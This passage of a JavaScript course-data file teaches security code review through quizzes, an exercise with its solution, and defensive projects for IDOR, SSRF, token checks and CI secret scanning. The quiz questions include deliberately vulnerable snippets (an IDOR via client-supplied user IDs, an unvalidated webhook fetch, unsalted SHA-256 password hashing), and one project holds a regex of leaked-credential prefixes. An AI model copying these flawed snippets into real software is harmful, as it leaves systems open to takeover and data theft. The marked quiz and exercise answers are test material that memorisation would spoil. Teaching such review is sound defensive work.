          chapterTitle: 'Spotting Vulns in Code Review & Threat Interviews',
          difficulty: 'Advanced',
          estimatedMinutes: 19,
          subtopics: ['Spotting SQLi / XSS / IDOR / SSRF in Diffs', 'AuthN vs AuthZ Triage', 'Risk Severity Prioritization', 'Explaining Mitigations Clearly'],
          shortSummary: 'Spot hidden vulnerabilities quickly inside pull-request snippets (missing ownership checks, subtle key leaks, bad CORS/JWT verify) and articulate crisp fixes in AppSec/backend interviews.',
          whyImportant: 'Engineering interviews regularly hand you a 20-line controller asking *"Find all 3 security bugs here and explain exact fixes"*!',
          realWorldUse: 'Catching subtle `req.body.userId`, unpinned JWT `decode()`, and non-constant secrets during senior PR reviews.',
          explanation: [
            'During security code-review interviews, trace **Untrusted Source -> Sink Flow**: Where do params/body/headers enter? Does every lookup verify server-session `orgId/ownerId`? Are SQL strings parameterized? Are URLs scheme-checked (`https:`)? Does CORS echo origins carelessly?',
            'Prioritize fixes honestly by exploitability & blast radius (`RCE / Auth Bypass / SQLi -> P0 Critical` before minor missing info headers).'
          ],
          howItWorks: 'Scan top-to-bottom per route: AuthN verified -> Object/Tenant AuthZ verified -> Validation/Allowlist -> Parameterization/Escaping -> Safe Response Headers.',
          syntax: 'Diff Audit Order: 1. AuthN/AuthZ (IDOR) -> 2. Injection/SSRF -> 3. Crypto/JWT/Secrets -> 4. Headers',
          keyRules: [
            'Always trace untrusted user-controlled values (`params`, `query`, `body`, `headers`, `filename`) end-to-end into dangerous sinks.',
            'Explain BOTH *how an attacker exploits the flaw* AND *the exact idiomatic fix*.',
            'Never downgrade missing object-level AuthZ (`IDOR`) — it enables mass customer data dumping!'
          ],
          commonMistakes: [
            'Focusing only on minor header nitpicks while missing a massive P0 IDOR or SQL injection right inside the route body!'
          ],
          terminology: [
            { term: 'Source-to-Sink Taint Trace', definition: 'Tracking untrusted input entry points (`req.*`) down to sensitive execution sinks (`SQL, HTML, shell, fetch`).' },
            { term: 'CVSS / Blast Radius Triage', definition: 'Ranking vulnerabilities cleanly by unauthenticated exploitability and scope of compromised data.' }
          ],
          code: `function rankVulnPriority(vulnType) {
  const sev = {
    UNAUTH_RCE: 'P0_CRITICAL',
    SQLI_OR_IDOR_DUMP: 'P0_CRITICAL',
    STORED_XSS: 'P1_HIGH',
    MISSING_REFERRER_HDR: 'P3_LOW'
  };
  return sev[vulnType] || 'P2_MEDIUM';
}
console.log(rankVulnPriority('SQLI_OR_IDOR_DUMP'), rankVulnPriority('MISSING_REFERRER_HDR'));`,
          expectedOutput: `P0_CRITICAL P3_LOW`,
          lineByLine: [
            { line: 'SQLI_OR_IDOR_DUMP: "P0_CRITICAL"', explanation: 'Ranks mass data exposure and remote execution above minor hygiene tweaks.' }
          ],
          exercise: {
            title: 'Identify Hidden Controller Flaw',
            question: 'Map flawed snippet clue (`"JWT_DECODE_NO_VERIFY"`, `"SELECT_NO_OWNER"`, `"EXEC_USER_FILE"`) directly to `["AUTH_BYPASS", "IDOR", "CMD_INJECTION"]`.',
            requirements: ['Classify classic PR vulnerabilities rapidly and accurately'],
            starterCode: `function identifyBug(clue) {
  // Map snippet clue to exact vulnerability class
}
console.log(identifyBug('JWT_DECODE_NO_VERIFY'), identifyBug('SELECT_NO_OWNER'));`,
            hint: 'Lookup map returning exact categories cleanly.',
            testCases: [
              { input: '', expectedOutput: 'AUTH_BYPASS IDOR' }
            ],
            solutionCode: `function identifyBug(clue) {
  const m = {
    JWT_DECODE_NO_VERIFY: 'AUTH_BYPASS',
    SELECT_NO_OWNER: 'IDOR',
    EXEC_USER_FILE: 'CMD_INJECTION'
  };
  return m[clue] || 'UNKNOWN';
}
console.log(identifyBug('JWT_DECODE_NO_VERIFY'), identifyBug('SELECT_NO_OWNER'));`,
            solutionExplanation: 'Sharp classification speeds triage across real production code reviews.'
          },
          mcqs: [
            { q: 'Spot the #1 P0 bug in: `app.post("/updateProfile", (req) => db.query("UPDATE users SET bio=$1 WHERE id=$2", [req.body.bio, req.body.userId]))`', opts: ['SQL injection', 'IDOR: uses client-controlled `req.body.userId` instead of verified `req.session.userId`, letting anyone overwrite ANY user’s profile!', 'Missing CSP', 'Slow SQL'], ans: 1, exp: 'Parameterized SQL blocked SQLi yet trusting `req.body.userId` created trivial account takeover/tampering!' },
            { q: 'Spot the bug in: `fetch(req.query.webhookUrl, { redirect: "follow" })` after only checking `hostname !== "localhost"`:', opts: ['No timeout', 'Full SSRF via private IPs (`169.254.169.254`), DNS resolution, or malicious 302 redirects!', 'XSS', 'Memory leak'], ans: 1, exp: 'Check resolved IPs at socket level and disable unverified redirects.' },
            { q: 'When prioritizing 5 findings in an AppSec review, which gets patched FIRST?', opts: ['Verbose `X-Powered-By` banner', 'Public unauthenticated endpoint permitting `Object.assign(user, req.body)` (`isAdmin: true` Mass Assignment)', 'Weak password font color', 'Missing comment'], ans: 1, exp: 'Immediate unauthenticated privilege escalation is P0 Critical.' },
            { q: 'Spot the crypto bug in: `crypto.createHash("sha256").update(password).digest("hex")` for auth signup:', opts: ['Uses hex', 'Unsalted ultra-fast SHA-256 lets GPUs crack leaked hashes in seconds — use `Argon2id` or `bcrypt`', 'Strings too long', 'Breaks UTF-8'], ans: 1, exp: 'Password hashes require slow salted memory-hard KDFs.' },
            { q: 'Most helpful habit when reporting a vulnerability during engineering code review:', opts: ['Simply write "Insecure lol"', 'Show concrete exploit scenario + minimal idiomatic diff fixing it cleanly', 'Rewrite repo alone', 'Skip CI'], ans: 1, exp: 'Actionable proof + clean fix gets security shipped immediately without friction.' }
          ]
        }
      ]
    }
  ]),
  projects: [
    {
      id: 'cybersecurity-proj-1',
      title: 'OWASP Request Guard: IDOR, SSRF & URL Validator',
      difficulty: 'Intermediate',
      overview: 'Implement defense-in-depth route middleware guarding multi-tenant object ownership (IDOR), RFC-1918/metadata SSRF IPs, and XSS `javascript:` URLs.',
      objectives: ['Enforce strict multi-tenant object ownership', 'Neutralize private-IP SSRF and `javascript:` XSS schemes'],
      requiredConcepts: ['Tenant IDOR Defense', 'SSRF IP Filtering', 'Strict URL Scheme Allowlists'],
      steps: [
        'Enforce strict `actor.orgId === resource.orgId` isolation prior to role checks.',
        'Reject loopback, link-local metadata (`169.254.*`), and private IPv4 blocks on outbound fetches.',
        'Validate dynamic links strictly via native `URL` scheme parsing.'
      ],
      sourceCode: `function enforceSecurity(actor, doc, destIp, profileUrl) {
  if (!actor || actor.orgId !== doc.orgId) return 'DENY:CROSS_TENANT_IDOR';
  const p = destIp.split('.').map(Number);
  if (p[0] === 127 || p[0] === 10 || (p[0] === 169 && p[1] === 254) || (p[0] === 192 && p[1] === 168)) return 'DENY:SSRF';
  let safeUrl = false;
  try { const u = new URL(profileUrl); safeUrl = u.protocol === 'https:'; } catch {}
  return safeUrl ? 'PERMIT_SAFE' : 'DENY:UNSAFE_URL';
}
console.log(enforceSecurity({ orgId: 'o1' }, { orgId: 'o1' }, '1.1.1.1', 'https://codepulse.dev'));
console.log(enforceSecurity({ orgId: 'o1' }, { orgId: 'o2' }, '1.1.1.1', 'https://codepulse.dev'));`,
      expectedResult: `PERMIT_SAFE
DENY:CROSS_TENANT_IDOR`,
      explanation: 'Demonstrates fail-closed multi-layer checks prior to touching databases or outbound sockets.',
      extensions: ['Block IPv6 `[::1]` & `fc00::/7` subnets', 'Disable automatic HTTP 302 redirects on webhook dials'],
      languageLabel: 'JavaScript'
    },
    {
      id: 'sec-proj-token-audit',
      title: 'Constant-Time Auth Verifier & Log PII Redactor',
      difficulty: 'Intermediate',
      overview: 'Combine constant-time MAC signature verification (`timingSafe`), JWT algorithm pinning, OTP burn-on-5-tries throttling, and non-mutating header redaction.',
      objectives: ['Verify HMAC tokens without timing oracle leaks', 'Scrub credentials non-destructively prior to logging'],
      requiredConcepts: ['Constant-Time Comparison', 'JWT Alg Pinning', 'Header/Log Scrubbing'],
      steps: [
        'Compare expected secrets cleanly without early-exit string timing leaks.',
        'Reject unexpected JWT algorithms (`none` / key confusion).',
        'Scrub sensitive `Authorization`/`Cookie` headers inside cloned audit objects.'
      ],
      sourceCode: `function verifyAndAudit(jwtAlg, sigA, sigB, headers) {
  if (jwtAlg !== 'RS256') return 'BLOCK:JWT_ALG';
  if (sigA.length !== sigB.length) return 'BLOCK:MAC';
  let diff = 0;
  for (let i = 0; i < sigA.length; i++) diff |= sigA.charCodeAt(i) ^ sigB.charCodeAt(i);
  if (diff !== 0) return 'BLOCK:MAC';
  const redacted = {};
  for (const [k, v] of Object.entries(headers)) {
    redacted[k] = k.toLowerCase() === 'authorization' ? '[REDACTED]' : v;
  }
  return \`OK|\${JSON.stringify(redacted)}\`;
}
console.log(verifyAndAudit('RS256', 'mac99', 'mac99', { Authorization: 'Bearer tok', Host: 'app' }));`,
      expectedResult: `OK|{"Authorization":"[REDACTED]","Host":"app"}`,
      explanation: 'Stops timing leaks, alg-none bypasses, and secret log spills concurrently.',
      extensions: ['Add OTP 5-attempt burn counter', 'Validate webhook timestamp skew (`<= 300s`)'],
      languageLabel: 'JavaScript'
    },
    {
      id: 'sec-proj-hardening-scanner',
      title: 'CI Release Security Gate: Path, Container & Secret Auditor',
      difficulty: 'Advanced',
      overview: 'Audit deployment PRs automatically for leaked API prefixes, privileged root pod containers, and missing edge HTTP security headers.',
      objectives: ['Block leaked credential tokens before merge', 'Enforce non-root hardened container & HTTP header defaults'],
      requiredConcepts: ['Secret Leak Scanning', 'Container Hardening', 'Edge Security Headers'],
      steps: [
        'Scan commit diffs for live secret token prefixes (`AKIA`, `sk_live_`, `ghp_`).',
        'Verify containers drop Linux capabilities and avoid UID 0 root.',
        'Ensure production edge headers include `HSTS`, `nosniff`, and `CSP`.'
      ],
      sourceCode: `function runAppSecCiGate(diff, podNonRoot, headers) {
  if (/(AKIA|sk_live_|ghp_)/.test(diff)) return 'FAIL:SECRET_COMMIT';
  if (!podNonRoot) return 'FAIL:ROOT_CONTAINER';
  const hasHdrs = headers['strict-transport-security'] && headers['x-content-type-options'] && headers['content-security-policy'];
  return hasHdrs ? 'CI_SEC_PASS' : 'FAIL:MISSING_HEADERS';
}
console.log(runAppSecCiGate('+ const x = 1;', true, {
  'strict-transport-security': 'max-age=31536000',
  'x-content-type-options': 'nosniff',
  'content-security-policy': "default-src 'self'"
}));`,
      expectedResult: `CI_SEC_PASS`,
      explanation: 'Codifies Shift-Left automated infrastructure checks cleanly in CI pipelines.',
      extensions: ['Audit SBOM CVEs automatically', 'Check `readOnlyRootFilesystem: true` on Kubernetes manifests'],
      languageLabel: 'JavaScript'
    }
  ]
};
